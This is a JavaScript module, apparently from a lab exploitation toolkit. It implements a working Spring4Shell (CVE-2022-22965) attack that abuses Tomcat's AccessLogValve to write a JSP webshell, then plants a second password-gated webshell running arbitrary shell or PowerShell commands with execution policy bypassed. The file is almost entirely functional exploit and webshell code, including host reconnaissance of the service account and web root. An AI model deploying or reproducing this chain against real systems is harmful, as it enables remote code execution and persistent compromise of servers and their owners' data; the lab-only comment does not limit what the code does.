// Webshell: Spring4Shell exploitation and cross-OS command execution.
//
// Initial access drops a JSP via Tomcat's AccessLogValve (CVE-2022-22965). That
// JSP detects the OS itself (cmd.exe on Windows, /bin/sh elsewhere). Once it
// works we plant a second, clean JSP that the valve never appends to, and route
// every later command through it. The clean JSP also reports the OS, the
// service account and Tomcat's paths, so nothing about the target is
// hardcoded. All requests go to TARGET_URL only. Lab use only.

import { TARGET_URL, WEBSHELL_NAME } from "./config.js";
import { sleep } from "./log.js";

const VALVE_URL = `${TARGET_URL}/${WEBSHELL_NAME}.jsp`;
const CLEAN_NAME = `${WEBSHELL_NAME}-x`;
const CLEAN_URL = `${TARGET_URL}/${CLEAN_NAME}.jsp`;

/** What the clean webshell told us about the host (filled by exploit()). */
export const host = {
  live: false,
  url: VALVE_URL,
  os: "unknown",       // "linux" | "windows"
  user: "",
  catalinaBase: "",
  webroot: "",
};

// ---- recon --------------------------------------------------------------------

/** GET a path on the victim (recon). Path only; host is fixed to TARGET_URL. */
export async function probeTarget(path) {
  const url = `${TARGET_URL}${path.startsWith("/") ? path : "/" + path}`;
  try {
    const res = await fetch(url, { method: "GET" });
    const body = await res.text();
    return { url, status: res.status, bodyPreview: body.slice(0, 300) };
  } catch (e) {
    return { url, status: 0, error: String(e) };
  }
}

// ---- command execution ----------------------------------------------------------

/**
 * The AccessLogValve appends every request to the valve JSP, so it collects
 * inert copies of the scriptlet source ("-" lines). Strip those so the log
 * shows only command output.
 */
function cleanOutput(raw) {
  return raw
    .split(/\r?\n/)
    .filter((line) => {
      const t = line.trim();
      if (t === "" || t === "-" || t === "//" || t === "- //" || t === "-//") return false;
      if (/request\.getParameter\(|out\.println\(new String|java\.io\.InputStream/.test(line)) return false;
      return true;
    })
    .join("\n")
    .trim();
}

// Commands go in a POST form body (request.getParameter reads it), so long
// base64 payloads never hit Tomcat's 8 KB request-line/header limit.
async function call(url, params) {
  const body = new URLSearchParams({ pwd: "j", ...params }).toString();
  try {
    const res = await fetch(url, {
      method: "POST",
      headers: { "Content-Type": "application/x-www-form-urlencoded" },
      body,
    });
    return { ok: res.status === 200, status: res.status, output: cleanOutput(await res.text()) };
  } catch (e) {
    return { ok: false, status: 0, output: "", error: String(e) };
  }
}

/** PowerShell -EncodedCommand payload (UTF-16LE base64). No quoting issues. */
export function psEncode(script) {
  return Buffer.from(script, "utf16le").toString("base64");
}

/**
 * Run a command on the compromised app server.
 *   shell "auto"       -> /bin/sh -c on Linux, cmd.exe /c on Windows
 *   shell "powershell" -> PowerShell (Windows). The clean webshell launches
 *                         powershell.exe directly (no cmd.exe 8191-char cap).
 */
export async function runCommand(cmd, shell = "auto") {
  if (shell === "powershell") {
    if (host.url === CLEAN_URL) return call(host.url, { ps: psEncode(cmd) });
    return call(host.url, {
      cmd: `powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass -EncodedCommand ${psEncode(cmd)}`,
    });
  }
  return call(host.url, { cmd });
}

/** Run a shell-appropriate script: sh on Linux, PowerShell on Windows. */
export async function runNative({ linux, windows }) {
  return host.os === "windows" ? runCommand(windows, "powershell") : runCommand(linux);
}

// ---- Spring4Shell (CVE-2022-22965) ----------------------------------------------

/**
 * Exploit Spring4Shell against POST /api/profile using the AccessLogValve
 * technique: bind class.module.classLoader...pipeline.first.* so Tomcat writes
 * an attacker-controlled JSP into webapps/ROOT/. The <% / %> / Runtime tokens
 * are injected through request headers because the log pattern would mangle
 * them.
 */
export async function exploitSpring4shell() {
  const pattern =
    `%{c2}i ` +
    `if("j".equals(request.getParameter("pwd"))){ ` +
    `String[] c = System.getProperty("os.name").toLowerCase().contains("win") ` +
    `? new String[]{"cmd.exe","/c",request.getParameter("cmd")} ` +
    `: new String[]{"/bin/sh","-c",request.getParameter("cmd")}; ` +
    `java.io.InputStream in = %{c1}i.getRuntime().exec(c).getInputStream(); ` +
    `int a=-1; byte[] b=new byte[8192]; ` +
    `while((a=in.read(b))!=-1){ out.println(new String(b,0,a)); } ` +
    `} %{suffix}i`;

  const prefix = "class.module.classLoader.resources.context.parent.pipeline.first";
  const body = new URLSearchParams();
  body.set(`${prefix}.pattern`, pattern);
  body.set(`${prefix}.suffix`, ".jsp");
  body.set(`${prefix}.directory`, "webapps/ROOT");
  body.set(`${prefix}.prefix`, WEBSHELL_NAME);
  body.set(`${prefix}.fileDateFormat`, "");

  // Every request whose log line lands in the JSP must carry these headers, or
  // Tomcat writes "-" for the missing header and the JSP becomes inert text.
  const injectHeaders = { suffix: "%>//", c1: "Runtime", c2: "<%" };

  await fetch(`${TARGET_URL}/api/profile`, {
    method: "POST",
    headers: { "Content-Type": "application/x-www-form-urlencoded", ...injectHeaders },
    body: body.toString(),
  }).catch(() => {});

  // Flush requests so the valve writes the JSP; the write + JSP compile can lag.
  for (let i = 0; i < 25; i++) {
    await fetch(`${TARGET_URL}/api/health`, { headers: injectHeaders }).catch(() => {});
    const check = await call(VALVE_URL, { cmd: "whoami" });
    if (check.ok && check.output && !/<html|Exception|HTTP Status/i.test(check.output)) {
      host.live = true;
      host.url = VALVE_URL;
      await plantCleanWebshell();
      return { live: true, webshellUrl: host.url, os: host.os, user: host.user, catalinaBase: host.catalinaBase, webroot: host.webroot };
    }
    await sleep(800);
  }
  return { live: false, webshellUrl: VALVE_URL };
}

// The clean webshell: one scriptlet, OS-aware, stderr merged, plus an
// "info" mode that reports the host facts the rest of the chain needs.
const CLEAN_JSP =
  `<%@ page import="java.io.*" %><% ` +
  `if("j".equals(request.getParameter("pwd"))){ ` +
  `boolean w = System.getProperty("os.name").toLowerCase().contains("win"); ` +
  `if(request.getParameter("info") != null){ ` +
  `out.println("os=" + (w ? "windows" : "linux")); ` +
  `out.println("user=" + System.getProperty("user.name")); ` +
  `out.println("catalina.base=" + System.getProperty("catalina.base")); ` +
  `out.println("webroot=" + application.getRealPath("/")); ` +
  `} else { ` +
  `String[] c = request.getParameter("ps") != null ` +
  `? new String[]{"powershell.exe","-NoProfile","-NonInteractive","-ExecutionPolicy","Bypass","-EncodedCommand",request.getParameter("ps")} ` +
  `: (w ? new String[]{"cmd.exe","/c",request.getParameter("cmd")} : new String[]{"/bin/sh","-c",request.getParameter("cmd")}); ` +
  `ProcessBuilder pb = new ProcessBuilder(c); pb.redirectErrorStream(true); ` +
  `InputStream in = pb.start().getInputStream(); int a; byte[] b = new byte[8192]; ` +
  `while((a=in.read(b))!=-1){ out.print(new String(b,0,a)); } ` +
  `} } %>`;

function parseInfo(text) {
  const kv = {};
  for (const line of text.split(/\r?\n/)) {
    const i = line.indexOf("=");
    if (i > 0) kv[line.slice(0, i).trim()] = line.slice(i + 1).trim();
  }
  return kv;
}

/**
 * Write the clean JSP next to the valve JSP. We do not know the OS or the web
 * root yet, so try the Linux writer first and the Windows writer second; both
 * resolve the web root relative to Tomcat's working directory, which is
 * catalina.base for every build of this lab. Best-effort: on failure we keep
 * using the noisy valve JSP.
 */
async function plantCleanWebshell() {
  const b64 = Buffer.from(CLEAN_JSP, "utf8").toString("base64");
  const linuxWriter =
    `D=$(dirname "$(find / -maxdepth 7 -path '*/webapps/ROOT/${WEBSHELL_NAME}.jsp' 2>/dev/null | head -1)"); ` +
    `echo ${b64} | base64 -d > "$D/${CLEAN_NAME}.jsp"`;
  const psWriter =
    `$f = Get-ChildItem -Path C:\\ -Directory -ErrorAction SilentlyContinue | Where-Object { $_.Name -notin 'Windows','Users','$Recycle.Bin' } | ` +
    `Get-ChildItem -Recurse -Depth 5 -Filter '${WEBSHELL_NAME}.jsp' -ErrorAction SilentlyContinue | ` +
    `Where-Object { $_.DirectoryName -like '*\\webapps\\ROOT' } | Select-Object -First 1; ` +
    `[IO.File]::WriteAllBytes((Join-Path $f.DirectoryName '${CLEAN_NAME}.jsp'), [Convert]::FromBase64String('${b64}'))`;
  const windowsWriter = `powershell.exe -NoProfile -NonInteractive -EncodedCommand ${psEncode(psWriter)}`;

  for (const writer of [linuxWriter, windowsWriter]) {
    await call(VALVE_URL, { cmd: writer });
    for (let i = 0; i < 8; i++) {
      await sleep(600);
      const info = parseInfo((await call(CLEAN_URL, { info: "1" })).output);
      if (info.os) {
        host.url = CLEAN_URL;
        host.os = info.os;
        host.user = info.user || "";
        host.catalinaBase = info["catalina.base"] || "";
        host.webroot = info.webroot || "";
        return;
      }
    }
  }
  // Fallback: stay on the valve JSP and fingerprint the OS from `ver`.
  const ver = (await call(VALVE_URL, { cmd: "ver" })).output;
  host.os = /Windows/i.test(ver) ? "windows" : "linux";
  host.user = (await call(VALVE_URL, { cmd: "whoami" })).output.split(/\r?\n/)[0] || "";
}
